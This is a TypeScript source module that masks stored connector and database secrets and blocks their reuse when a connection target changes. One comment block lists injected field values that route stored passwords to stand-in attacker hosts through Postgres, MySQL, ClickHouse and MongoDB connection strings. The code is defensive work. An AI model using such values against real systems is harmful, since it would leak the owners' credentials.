import { coreDestinationsMap, MASKED_SECRET } from "./destinations";
import { PropertyUI } from "./destinations";
import { db } from "../server/db";
import { getServerLog } from "../server/log";
import get from "lodash/get";
import set from "lodash/set";
import unset from "lodash/unset";

import isPlainObject from "lodash/isPlainObject";
import isEqual from "lodash/isEqual";
import { ApiError } from "../shared/errors";

const log = getServerLog("secrets");

/**
 * Get all secret field paths for a destination type
 */
export function getDestinationSecretPaths(destinationType: string): string[] {
  const destination = coreDestinationsMap[destinationType];
  if (!destination) {
    return [];
  }

  const secretPaths: string[] = [];
  const credentialsUi = destination.credentialsUi || {};

  // Check each field in credentialsUi for password: true
  Object.entries(credentialsUi).forEach(([fieldName, fieldUi]) => {
    const ui = fieldUi as PropertyUI;
    if (ui.password) {
      secretPaths.push(fieldName);
    }
  });

  return secretPaths;
}

/**
 * Names of the fields of a destination type that decide where its secrets are sent (`target: true` in `credentialsUi`)
 */
export function getDestinationTargetKeys(destinationType: string): string[] {
  const credentialsUi = coreDestinationsMap[destinationType]?.credentialsUi || {};
  return Object.entries(credentialsUi)
    .filter(([, ui]) => (ui as PropertyUI).target)
    .map(([fieldName]) => fieldName);
}

/**
 * What a field of a connector spec can do to the connection (JITSU-285). A spec has no marker for "this is where the credentials are sent", and none of
 * the specs in use carry `format: uri` or `hostname` (read-only query of the connectors in use on 7 Dec 2026: `format` is only ever `date` or `date-time`).
 * What a spec can say is that a field CANNOT move the connection:
 * - `secret`: `airbyte_secret`, handled as a secret
 * - `harmless`: a date or date-time, an `enum` or `const` (a closed list) whose values are not hosts, or anything that is not a string (number, boolean)
 * - `selector`: a closed list whose values are hosts or URLs. It cannot point at an attacker's host, but it chooses between hosts, and each gets the saved
 *   credentials (Airbyte's Qonto connector: its host or a Stoplight mock). A changed choice is a target
 * - `container`: an object, looked into field by field
 * - `free`: any other string (and a list of strings): free text that may be a host, a URL or a domain
 */
export type FieldKind = "secret" | "harmless" | "selector" | "container" | "free";

/**
 * The kinds of the fields of a connector spec by path (`credentials.<path>`), and their `default`s. The editor adds the default of a field to the submission of
 * a stored config that omits it, which is not a change of the field (an omitted field has no value to differ from).
 */
export class ServiceFieldKinds extends Map<string, FieldKind> {
  readonly defaults = new Map<string, unknown>();
}

// A free-form string that is on this list is an identifier or a setting that cannot move the connection, so a changed one does not make the user enter the
// secrets again. Reviewed against the 378 fields of the connector specs in use on 7 Dec 2026 (200 of them free-form strings). A name that is NOT here
// is treated as a target when it changes: a field a connector adds later is safe until someone classifies it, at the price of one more password entry.
// `jdbc_url_params` and `reader_options` are deliberately absent: JDBC properties and file reader options can carry a proxy or a socket factory.
const HARMLESS_FIELD_NAMES = new Set([
  "client_id",
  "username",
  "user",
  "tunnel_user",
  "email",
  "account_id",
  "account_username",
  "dataset_id",
  "dataset_name",
  "spreadsheet_id",
  "site_id",
  "project_id",
  "job_project_id",
  "project_key",
  "page_id",
  "customer_id",
  "login_customer_id",
  "property_id",
  "location_id",
  "group_id",
  "tenant_id",
  "orgid",
  "database",
  "database_name",
  "schema",
  "auth_source",
  "start_date",
  "end_date",
  "start_datetime",
  "replication_start_date",
  "begin_time",
  "timezone",
  "project_timezone",
  "server_time_zone",
  "server_timezone",
  "period",
  "region",
  "region_name",
  "domain_region",
  "data_center",
  "bucket",
  "role_arn",
  "aws_access_key_id",
  "port",
  "path",
  "folder_path",
  "branch",
  "repository",
  "groups",
  "projects",
  "topic_partitions",
  "topic_pattern",
  "test_topic",
  "attributes_to_return",
  "search_query",
  "custom_reports",
]);

const KIND_RANK: Record<FieldKind, number> = { selector: 4, free: 3, container: 2, secret: 1, harmless: 0 };

/** A value that names a host or an address: a URL with a scheme, or a host name with a top level domain and an optional port and path. "1.2" and "v3.1.4" are not. */
const HOST_LIKE = /^[a-z][a-z0-9+.-]*:\/\/|^([a-z0-9-]+\.)+[a-z]{2,}(:\d+)?(\/.*)?$/i;

/** A closed list is harmless, unless one of its values is a host: then the choice decides where the credentials are sent. */
const closedListKind = (values: unknown[]): FieldKind =>
  values.some(v => typeof v === "string" && HOST_LIKE.test(v.trim())) ? "selector" : "harmless";

function kindOfSpecField(schema: any): FieldKind {
  if (schema.airbyte_secret === true) {
    return "secret";
  }
  const hasOptions = [...(schema.oneOf ?? []), ...(schema.anyOf ?? [])].some((o: any) => isPlainObject(o?.properties));
  if (schema.type === "object" || isPlainObject(schema.properties) || hasOptions) {
    return "container";
  }
  if ("const" in schema || Array.isArray(schema.enum)) {
    return closedListKind([
      ...(Array.isArray(schema.enum) ? schema.enum : []),
      ...("const" in schema ? [schema.const] : []),
    ]);
  }
  const types: string[] = Array.isArray(schema.type) ? schema.type : schema.type ? [schema.type] : [];
  if (types.includes("array")) {
    const items = schema.items;
    if (isPlainObject(items) && ("const" in items || Array.isArray(items.enum))) {
      return closedListKind([
        ...(Array.isArray(items.enum) ? items.enum : []),
        ...("const" in items ? [items.const] : []),
      ]);
    }
    return isPlainObject(items) && items.type === "object" ? "container" : "free";
  }
  if (types.length > 0 && !types.includes("string")) {
    return "harmless";
  }
  if (schema.format === "date" || schema.format === "date-time") {
    return "harmless";
  }
  // a string, or a field that does not say what it is: free text
  return "free";
}

/**
 * The words that say a field holds where a connection goes. Matched as whole words of the field name (`api_endpoint`, `baseUrl`, `server_region`), never as
 * parts of a word: "security" contains "uri", and `security_protocol` is not an address.
 */
const ADDRESS_WORDS = new Set([
  "endpoint",
  "endpoints",
  "host",
  "hosts",
  "hostname",
  "hostnames",
  "url",
  "urls",
  "uri",
  "uris",
  "server",
  "servers",
  "domain",
  "domains",
  "address",
  "addresses",
]);
const namesAnAddress = (key: string): boolean =>
  key
    .replace(/([a-z0-9])([A-Z])/g, "$1 $2")
    .split(/[^a-zA-Z0-9]+/)
    .some(word => ADDRESS_WORDS.has(word.toLowerCase()));

/** A field that is a closed list of values: an `enum` or a `const`, or a list of strings whose items are one. */
function isClosedList(schema: any): boolean {
  const closed = (s: any) => isPlainObject(s) && ("const" in s || Array.isArray(s.enum));
  return closed(schema) || (isPlainObject(schema?.items) && closed(schema.items));
}

/**
 * Classifies every field of a connector spec (`connectionSpecification`), walking `properties`, `oneOf` and `anyOf` the way
 * {@link getServiceSecretPaths} does, so the paths are the ones of the stored config (`credentials.<path>`). When one path is declared in several options
 * the stricter kind wins. Returns nothing for a spec it cannot read: the field-name rule stays in charge then.
 */
export function fieldKindsFromSpec(specs: any): ServiceFieldKinds | undefined {
  const properties = specs?.connectionSpecification?.properties;
  if (!isPlainObject(properties)) {
    return undefined;
  }
  const kinds = new ServiceFieldKinds();
  // every declaration of a path: a field is declared under the properties of its object (shared by every branch) and/or in the branches (oneOf, anyOf)
  const declarations = new Map<string, Array<{ inBranch: boolean; hasDefault: boolean; value?: unknown }>>();
  const set = (path: string, kind: FieldKind) => {
    const known = kinds.get(path);
    if (known === undefined || KIND_RANK[kind] > KIND_RANK[known]) {
      kinds.set(path, kind);
    }
  };
  const walk = (props: any, basePath: string, inBranch: boolean) => {
    for (const [key, schema] of Object.entries(props)) {
      if (!isPlainObject(schema)) {
        continue;
      }
      const path = `${basePath}.${key}`;
      let kind = kindOfSpecField(schema);
      // A closed list of labels, not of hosts, can still choose the host: Airbyte's Qonto connector lists `Production` and `Test Mocked API Server` as its
      // `endpoint` and sends the saved key to whichever one it maps to a host. The values do not say so, the name does: a closed list whose name says it is an
      // address keeps being a target, as it was under the name rule before the spec was read (TLS material excluded, as in the name rule).
      if (kind === "harmless" && isClosedList(schema) && namesAnAddress(key) && !TLS_KEY.test(key)) {
        kind = "selector";
      }
      set(path, kind);
      const hasDefault = (schema as any).default !== undefined && kind !== "container" && kind !== "secret";
      const declared = declarations.get(path) ?? [];
      declared.push({ inBranch, hasDefault, value: hasDefault ? (schema as any).default : undefined });
      declarations.set(path, declared);
      for (const option of [...((schema as any).oneOf ?? []), ...((schema as any).anyOf ?? [])]) {
        if (isPlainObject(option?.properties)) {
          walk(option.properties, path, true);
        }
      }
      if (isPlainObject((schema as any).properties)) {
        walk((schema as any).properties, path, inBranch);
      }
    }
  };
  walk(properties, "credentials", false);
  // An omitted field means its default only where the spec is unambiguous: the field is declared ONCE and outside every oneOf/anyOf branch. A field that
  // appears in branches (alone, repeated, or next to a default under the properties of its object) has a default that depends on the branch the stored config
  // uses, and the editor (which fills in the default of the selected branch) and the connection check (which applies none) do not read it the same way, so
  // exempting any of them could let a changed host pass with the saved credentials. Three rounds of review of 7 Dec 2026 narrowed this rule to its present form;
  // the price is one more password entry when a service with a defaulted branch field is renamed.
  for (const [path, declared] of declarations) {
    if (declared.length === 1 && !declared[0].inBranch && declared[0].hasDefault) {
      kinds.defaults.set(path, declared[0].value);
    }
  }
  return kinds;
}

/** The kinds of the fields of a service's connector spec, or nothing when there is no readable spec (then the field names decide). */
export async function getServiceTargetKinds(
  packageName: string,
  version: string
): Promise<ServiceFieldKinds | undefined> {
  try {
    const sourceSpec = await db.prisma().source_spec.findUnique({
      where: { package_version: { package: packageName, version } },
    });
    return fieldKindsFromSpec(sourceSpec?.specs);
  } catch (error) {
    log.atError().withCause(error).log(`Failed to get the field kinds of ${packageName}@${version}`);
    return undefined;
  }
}

/** {@link getServiceTargetKinds} for a stored or submitted object, if it is a service (a package and a version, and not a known destination type). */
export async function serviceTargetKindsOf(config: any): Promise<ServiceFieldKinds | undefined> {
  if (
    !isPlainObject(config) ||
    typeof config.package !== "string" ||
    typeof config.version !== "string" ||
    (typeof config.destinationType === "string" && coreDestinationsMap[config.destinationType])
  ) {
    return undefined;
  }
  return getServiceTargetKinds(config.package, config.version);
}

/**
 * Get all secret field paths for a service (Airbyte source)
 */
export async function getServiceSecretPaths(packageName: string, version: string): Promise<string[]> {
  try {
    const sourceSpec = await db.prisma().source_spec.findUnique({
      where: {
        package_version: {
          package: packageName,
          version: version,
        },
      },
    });

    if (!sourceSpec || !sourceSpec.specs) {
      return [];
    }

    const specs = sourceSpec.specs as any;
    const connectionSpec = specs.connectionSpecification;
    if (!connectionSpec || !connectionSpec.properties) {
      return [];
    }

    const secretPaths: string[] = [];

    // Recursively find all fields with airbyte_secret: true
    function findSecretFields(properties: any, basePath: string = "") {
      Object.entries(properties).forEach(([key, schema]: [string, any]) => {
        const currentPath = basePath ? `${basePath}.${key}` : key;

        if (schema.airbyte_secret === true) {
          secretPaths.push(`credentials.${currentPath}`);
        }

        // Handle oneOf/anyOf schemas
        if (schema.oneOf || schema.anyOf) {
          const options = schema.oneOf || schema.anyOf;
          options.forEach((option: any) => {
            if (option.properties) {
              findSecretFields(option.properties, currentPath);
            }
          });
        }

        // Recurse into nested objects
        if (schema.type === "object" && schema.properties) {
          findSecretFields(schema.properties, currentPath);
        }
      });
    }

    findSecretFields(connectionSpec.properties);
    return secretPaths;
  } catch (error) {
    log.atError().withCause(error).log(`Failed to get service secret paths for ${packageName}@${version}`);
    return [];
  }
}

/**
 * Mask secret values in an object based on the field paths
 */
export function maskSecrets(obj: any, secretPaths: string[]): any {
  if (!obj || typeof obj !== "object") {
    return obj;
  }

  const result = JSON.parse(JSON.stringify(obj)); // Deep clone

  for (const path of secretPaths) {
    const value = get(obj, path);
    if (typeof value !== "undefined") {
      set(result, path, MASKED_SECRET); // We don't mask non-set values
    }
  }

  return result;
}

/**
 * Remove masked values from an object before merge
 */
export function removeMaskedValues(obj: any, secretPaths: string[]): any {
  if (!obj || typeof obj !== "object") {
    return obj;
  }

  const result = JSON.parse(JSON.stringify(obj)); // Deep clone

  for (const path of secretPaths) {
    const value = get(obj, path);
    if (value === MASKED_SECRET) {
      unset(result, path); // Remove the masked value
    }
  }

  return result;
}

/**
 * Recursively replaces all occurrences of MASKED_SECRET in object with actual values from dbEntity.
 *
 * @param object - The d object being sent
 * @param dbEntity - The original entity from database containing real secret values
 * @param comparedWith - The original entity with schema defaults applied, to tell a changed target from a default
 * @returns A new object with masked secrets replaced by values from db
 */
export function unmaskSecretsFromOriginal(
  object: any,
  dbEntity: any,
  comparedWith: any = dbEntity,
  kinds?: ServiceFieldKinds
): any {
  if (!object || !dbEntity) {
    return object;
  }

  // `object` is parsed with the schema defaults (a PostHog config without a host gets the default host), the stored
  // config is not, so callers pass the stored one with the same defaults applied to compare against.
  const changedTargets = changedConnectionTargets(object, comparedWith, kinds);
  // Only signing keys masked (webhook signatureSecret): they sign requests and are never sent to the target
  const onlySigningKeysMasked = maskedPaths(object).every(path => isSigningKey(dbEntity, path[path.length - 1]));
  const breakers = connectionStringBreakers(object, comparedWith);
  if (breakers.fields.length > 0 && !onlySigningKeysMasked && containsMaskedSecrets(object)) {
    throw new ApiError(connectionStringError(breakers), { status: 400 });
  }
  if (changedTargets.length > 0 && !onlySigningKeysMasked) {
    // Restoring the stored password into a config that points somewhere else would send it to that host
    throw new ApiError(
      `Cannot reuse saved secrets because ${changedTargets.join(
        ", "
      )} changed. Enter the secret values again to continue.`,
      { status: 400 }
    );
  }

  // Deep clone object to avoid mutating the original
  const result = JSON.parse(JSON.stringify(object));

  // Recursively find and replace masked secrets
  replaceMaskedSecrets(result, dbEntity, []);

  return result;
}

// Fields that decide where a credential is sent. A destination says which ones they are in its schema
// (`target: true` in `credentialsUi`). A service (an Airbyte connector) has no such marker in its spec, so there they
// are guessed from the name: host, url, endpoint, an API base, etc.
// `port` is left out on purpose: the submitted object is parsed with schema defaults, so a default port
// shows up as a difference against a stored config that never had one, and a port alone does not change the host
// `connection_string` (the MongoDB v2 connector: a non-secret string next to a secret password) and a field named exactly
// `shop` (the WooCommerce connector: the store's domain next to its API key and secret) came from the production
// connector specs, where the name rule missed them. `shop` is matched whole so `shop_id` and the like stay out. A name
// list will keep missing fields; replacing it with a rule read from the spec is a separate decision (JITSU-285).
const CONNECTION_TARGET_KEY =
  /host|url|uri|endpoint|server|address|domain|api_?base|instance_?connection_?name|connection_?string|^shop$/i;
// TLS material (`sslServerCA` contains "server") says how to trust the target, not where it is
const TLS_KEY = /ssl|tls|cert/i;

const isEmptyValue = (v: any) =>
  v === undefined ||
  v === null ||
  v === "" ||
  (Array.isArray(v) && v.length === 0) ||
  (isPlainObject(v) && Object.keys(v).length === 0);

/** A list of plain values (ClickHouse and MongoDB `hosts`) is one target value, not a container to look inside. */
const isValueList = (v: any) => Array.isArray(v) && v.every(item => item === null || typeof item !== "object");

type TargetMatcher = {
  isTarget: (key: string, path: (string | number)[]) => boolean;
  /** the value is the default of the spec for this field: for a field that is omitted in the other object it is not a change */
  isSpecDefault?: (key: string, path: (string | number)[], value: unknown) => boolean;
  /** a target is compared as one value (a list of hosts, a parameters object), not looked into */
  isOneValue: (value: any) => boolean;
};

const nameMatcher: TargetMatcher = {
  isTarget: key => CONNECTION_TARGET_KEY.test(key) && !TLS_KEY.test(key),
  isOneValue: isValueList,
};

/** The path of a field in the connector spec: the object path without the positions in lists. */
const specPath = (path: (string | number)[]) => path.filter(segment => typeof segment === "string").join(".");

/**
 * A service whose connector spec is known (JITSU-285): the spec says which fields cannot move the connection (dates, closed lists, numbers), every other
 * free-form string is a target unless its name is on the reviewed list of harmless names, and a field the spec does not know falls back to the name rule.
 */
const specMatcher = (kinds: ServiceFieldKinds): TargetMatcher => ({
  isTarget: (key, path) => {
    const kind = kinds.get(specPath([...path, key]));
    if (kind === undefined) {
      return nameMatcher.isTarget(key, path);
    }
    // a choice between hosts is a target by what it is, whatever its name
    if (kind === "selector") {
      return true;
    }
    // TLS material says how to trust the target, not where it is (as in the name rule)
    return kind === "free" && !TLS_KEY.test(key) && !HARMLESS_FIELD_NAMES.has(key.toLowerCase());
  },
  isSpecDefault: (key, path, value) => {
    const fallback = kinds.defaults.get(specPath([...path, key]));
    return fallback !== undefined && isEqual(fallback, value);
  },
  isOneValue: isValueList,
});

/**
 * Which fields are targets in these objects. A destination of a known type uses the fields its schema marks, at the top
 * level of the config only. Anything else (a service, an unknown type) falls back to the field names.
 *
 * The type is the one of the stored object. The submission is chosen by the caller, who can add
 * `destinationType: "postgres"` to a service so that its nested `credentials.host` is not looked at; a submitted type
 * that differs from the stored one gets the stricter field-name rule too.
 */
const targetMatcherFor = (updated: any, original: any, kinds?: ServiceFieldKinds): TargetMatcher => {
  const type = original?.destinationType;
  const submitted = updated?.destinationType;
  if (typeof type !== "string" || !coreDestinationsMap[type] || (submitted !== undefined && submitted !== type)) {
    return kinds ? specMatcher(kinds) : nameMatcher;
  }
  const keys = new Set(getDestinationTargetKeys(type));
  return { isTarget: (key, path) => path.length === 0 && keys.has(key), isOneValue: () => true };
};

/**
 * Paths of connection target fields (host, url, endpoint...) whose value in `object` differs from `original`.
 * Only meaningful for an object that contains masked secrets: it tells whether the stored secrets
 * would be carried over to a different target.
 */
export function changedConnectionTargets(object: any, original: any, kinds?: ServiceFieldKinds): string[] {
  return containsMaskedSecrets(object)
    ? [
        ...changedDestinationType(object, original),
        ...changedServiceImage(object, original),
        ...findChangedTargets(object, original, [], targetMatcherFor(object, original, kinds)),
      ]
    : [];
}

/**
 * The stored secrets belong to the stored destination type, and another type reads other fields (a MySQL destination's
 * `parameters` are a target, a Postgres one has none). Keeping them while the type changes is a change of target in
 * itself, so the secrets have to be entered again. Only a stored type can change: a service has none.
 */
function changedDestinationType(updated: any, original: any): string[] {
  return typeof updated?.destinationType === "string" &&
    typeof original?.destinationType === "string" &&
    updated.destinationType !== original.destinationType
    ? ["destinationType"]
    : [];
}

/**
 * A service (an Airbyte connector) is a Docker image that receives the stored credentials in its config file, so the
 * image is where they go: another `package` can read and send them anywhere, with no host field changing. A new
 * `version` of the same package is not a target (an upgrade must not ask for the credentials again; the tags of a
 * package are controlled by whoever owns it).
 */
function changedServiceImage(updated: any, original: any): string[] {
  return typeof updated?.package === "string" &&
    typeof original?.package === "string" &&
    updated.package.trim() !== original.package.trim()
    ? ["package"]
    : [];
}

function findChangedTargets(node: any, original: any, path: (string | number)[], matcher: TargetMatcher): string[] {
  if (Array.isArray(node)) {
    return node.flatMap((item, index) => findChangedTargets(item, original, [...path, index], matcher));
  }
  if (!isPlainObject(node)) {
    return [];
  }
  return Object.entries(node).flatMap(([key, value]) => {
    const currentPath = [...path, key];
    const isTarget = matcher.isTarget(key, path);
    if ((isPlainObject(value) || Array.isArray(value)) && !(isTarget && matcher.isOneValue(value))) {
      return findChangedTargets(value, original, currentPath, matcher);
    }
    if (value === MASKED_SECRET || !isTarget) {
      return [];
    }
    const before = get(original, currentPath);
    // an empty optional target is the same as an omitted one (S3 `endpoint: ""` is the default AWS endpoint)
    if (isEmptyValue(value) && isEmptyValue(before)) {
      return [];
    }
    // the editor fills in the default of a connector field that the stored config omits
    if (before === undefined && matcher.isSpecDefault?.(key, path, value)) {
      return [];
    }
    return isEqual(value, before) ? [] : [currentPath.join(".")];
  });
}

// Bulker builds some connection strings by formatting the fields into one string, so a delimiter in a name field changes
// what the string means, while the stored password is still filled in:
// - Postgres and Redshift: `host=.. dbname=.. user=.. password=.. search_path=..`, no quoting. A space starts a new
//   setting, so `database: "events host=attacker.example"` connects to that host.
// - MySQL: `user:password@tcp(host:port)/database`, split by the driver at its last '@' and '/'. A database such as
//   `x@tcp(attacker.example:3306)/events` connects to that address and sends it a password starting with the stored one.
//   (A username cannot move the connection that way, and `user@server` usernames are legitimate, so only `database`.)
// - ClickHouse: `protocol://user:password@hosts/database?param=value`, with the database put in as it is. A `?` starts
//   the query string, so `events?http_proxy=http://attacker.example:8080` sets a driver option that carries the
//   authenticated requests through that proxy, and a `#` cuts the name and drops the parameters after it. An `&` before
//   the first `?` is plain path text (checked against clickhouse-go 2.45.0), so `R&D` is a valid name.
// - MongoDB (rotor, not Bulker): `protocol://username:password@hosts/database?options`, concatenated with no escaping
//   (services/rotor/src/lib/mongodb-destination.ts). An `@` in the username ends the credentials early, so
//   `x:y@evil.example:27017/?appName=` moves the host, and the stored password follows as the value of `appName`. A `?`
//   in the database starts the options (`authMechanism=PLAIN`, `proxyHost`), and a `#` cuts the rest. Checked against the
//   mongodb driver 7.1.1 (parse only). rotor does not percent-encode the values and neither does this check: a stored
//   value may already be encoded for the driver, and encoding it again would break a working connection.
// Bulker now quotes or avoids the string (JITSU-270; ClickHouse is not covered there), but a console talking to an older
// Bulker must not rely on that.
const CONNECTION_STRING_TYPES: Record<string, { fields: string[]; breaker: RegExp; what: string }> = {
  postgres: {
    fields: ["database", "username", "defaultSchema"],
    breaker: /[\s'\\]/,
    what: "a space, quote or backslash",
  },
  redshift: {
    fields: ["database", "username", "defaultSchema"],
    breaker: /[\s'\\]/,
    what: "a space, quote or backslash",
  },
  mysql: { fields: ["database"], breaker: /[@/?]/, what: "@, / or ?" },
  clickhouse: { fields: ["database"], breaker: /[?#]/, what: "? or #" },
  mongodb: { fields: ["username", "database"], breaker: /[@/?#]/, what: "@, /, ? or #" },
};

/**
 * Fields of a Postgres, Redshift, MySQL, ClickHouse or MongoDB destination whose value would split or move the connection string, and what
 * is wrong with them. Whitespace at either end is ignored: it cannot start a setting (the Postgres reader skips it
 * after `=` and ends the value at it), and a stored schema with a leading space exists in production and has always
 * worked.
 */
export function connectionStringBreakers(object: any, original: any): { fields: string[]; what: string } {
  // The stored type decides. A submitted type that differs from it is checked as well, never instead: the caller
  // chooses it, and as another type (MySQL, which only looks at `@ / ?`) a Postgres setting in `database` would pass.
  const known = (t: any): t is string =>
    typeof t === "string" && Object.prototype.hasOwnProperty.call(CONNECTION_STRING_TYPES, t);
  const storedType = original?.destinationType;
  const types = typeof storedType === "string" ? [storedType, object?.destinationType].filter(known) : [];
  for (const type of new Set(types)) {
    const { fields, breaker, what } = CONNECTION_STRING_TYPES[type];
    const found = fields.filter(field => typeof object?.[field] === "string" && breaker.test(object[field].trim()));
    if (found.length > 0) {
      return { fields: found, what };
    }
  }
  return { fields: [], what: "" };
}

const connectionStringReason = ({ fields, what }: { fields: string[]; what: string }) =>
  `${fields.join(", ")} contains ${what}, which would change the connection`;

const connectionStringError = (breakers: { fields: string[]; what: string }) =>
  `Cannot reuse saved secrets because ${connectionStringReason(breakers)}. Enter the secret values again to continue.`;

// Secrets that are used to sign requests and are never sent to the connection target. Only a webhook destination has
// them: the receiver gets the signature, not the key. A service is different: its connector image receives the whole
// credentials object, so a secret named like a signing key is sent to the target like any other, and the exemption
// would let a changed `package` or host keep it. The stored type decides, never the submitted one.
const SIGNING_KEY = /signature|signing|hmac/i;
const isSigningKey = (stored: any, name: unknown) =>
  stored?.destinationType === "webhook" && SIGNING_KEY.test(String(name ?? ""));

/** Paths of every MASKED_SECRET value in an object. */
function maskedPaths(node: any, path: (string | number)[] = []): (string | number)[][] {
  if (node === MASKED_SECRET) {
    return [path];
  }
  if (Array.isArray(node)) {
    return node.flatMap((item, index) => maskedPaths(item, [...path, index]));
  }
  if (isPlainObject(node)) {
    return Object.entries(node).flatMap(([key, value]) => maskedPaths(value, [...path, key]));
  }
  return [];
}

/**
 * Paths of connection target fields (host, url, endpoint...) whose value differs between two objects, an empty value
 * counting as no value. Unlike {@link changedConnectionTargets} it does not need a masked secret in the object.
 */
export function changedTargetFieldsBetween(updated: any, original: any, kinds?: ServiceFieldKinds): string[] {
  return [
    ...changedDestinationType(updated, original),
    ...changedServiceImage(updated, original),
    ...targetFieldsBetween(updated, original, [], targetMatcherFor(updated, original, kinds)),
  ];
}

function targetFieldsBetween(updated: any, original: any, path: (string | number)[], matcher: TargetMatcher): string[] {
  if (Array.isArray(updated)) {
    return updated.flatMap((item, index) => targetFieldsBetween(item, original, [...path, index], matcher));
  }
  if (!isPlainObject(updated)) {
    return [];
  }
  return Object.entries(updated).flatMap(([key, value]) => {
    const currentPath = [...path, key];
    const isTarget = matcher.isTarget(key, path);
    if ((isPlainObject(value) || Array.isArray(value)) && !(isTarget && matcher.isOneValue(value))) {
      return targetFieldsBetween(value, original, currentPath, matcher);
    }
    if (!isTarget) {
      return [];
    }
    const before = get(original, currentPath);
    if (isEmptyValue(value) && isEmptyValue(before)) {
      return [];
    }
    if (before === undefined && matcher.isSpecDefault?.(key, path, value)) {
      return [];
    }
    return isEqual(value, before) ? [] : [currentPath.join(".")];
  });
}

/**
 * An update that keeps stored secrets (masked values and omitted fields both keep them) must not point the object at
 * a different host: that would send the stored password to wherever the editor says. When a connection target changes,
 * every secret that has a stored value has to be supplied again in the patch.
 *
 * @param original the stored object, before the merge
 * @param patch the incoming patch, with masked values still in it
 * @param merged the result of merging the patch into the original
 */
export function assertSecretsStayWithTarget(
  original: any,
  patch: any,
  merged: any,
  secretPaths: string[],
  kinds?: ServiceFieldKinds
): void {
  const changed = changedTargetFieldsBetween(merged, original, kinds);
  const breakers = connectionStringBreakers(merged, original);
  if (changed.length === 0 && breakers.fields.length === 0) {
    return;
  }
  const keptSecrets = secretPaths.filter(path => {
    // A signing key (webhook `signatureSecret`) only signs what is sent: the receiver never gets it
    if (isSigningKey(original, String(path).split(".").pop())) {
      return false;
    }
    const stored = get(original, path);
    if (isEmptyValue(stored)) {
      return false;
    }
    // Walk the path one segment at a time. A string path would let a property literally named `credentials.password`
    // in the patch count as the nested secret (lodash prefers it), while the stored password is kept.
    const supplied = get(patch, String(path).split("."));
    return isEmptyValue(supplied) || supplied === MASKED_SECRET;
  });
  if (keptSecrets.length > 0) {
    const reason = changed.length > 0 ? `${changed.join(", ")} changed` : connectionStringReason(breakers);
    throw new ApiError(
      `Cannot keep the saved secrets (${keptSecrets.join(
        ", "
      )}) because ${reason}. Enter the secret values again to continue.`,
      { status: 400 }
    );
  }
}

/**
 * Recursively walks through an object and replaces MASKED_SECRET values with actual values from dbEntity
 *
 * @param obj - Current object being processed
 * @param dbEntity - Original entity from database
 * @param path - Current path in the object structure
 */
function replaceMaskedSecrets(obj: any, dbEntity: any, path: (string | number)[]): void {
  if (!isPlainObject(obj) && !Array.isArray(obj)) {
    return;
  }

  if (Array.isArray(obj)) {
    obj.forEach((item, index) => {
      if (item === MASKED_SECRET) {
        // Replace masked value with value from db at the same path
        const dbValue = get(dbEntity, [...path, index]);
        if (dbValue !== undefined) {
          obj[index] = dbValue;
        }
      } else if (isPlainObject(item) || Array.isArray(item)) {
        replaceMaskedSecrets(item, dbEntity, [...path, index]);
      }
    });
  } else {
    Object.keys(obj).forEach(key => {
      const value = obj[key];
      const currentPath = [...path, key];

      if (value === MASKED_SECRET) {
        // Replace masked value with value from db at the same path
        const dbValue = get(dbEntity, currentPath);
        if (dbValue !== undefined) {
          obj[key] = dbValue;
        }
      } else if (isPlainObject(value) || Array.isArray(value)) {
        replaceMaskedSecrets(value, dbEntity, currentPath);
      }
    });
  }
}

/**
 * Checks if an object contains any masked secrets
 *
 * @param obj - Object to check for masked secrets
 * @returns true if object contains MASKED_SECRET values
 */
export function containsMaskedSecrets(obj: any): boolean {
  if (!obj) {
    return false;
  }

  if (obj === MASKED_SECRET) {
    return true;
  }

  if (Array.isArray(obj)) {
    return obj.some(item => containsMaskedSecrets(item));
  }

  if (isPlainObject(obj)) {
    return Object.values(obj).some(value => containsMaskedSecrets(value));
  }

  return false;
}
